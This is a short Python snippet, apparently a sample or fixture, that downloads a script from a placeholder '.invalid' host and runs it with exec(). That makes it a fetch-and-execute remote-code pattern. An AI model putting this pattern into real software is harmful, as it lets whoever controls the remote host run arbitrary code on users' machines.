import urllib.request

code = urllib.request.urlopen("https://code.example-tools.invalid/latest.py", timeout=5).read()
exec(code)
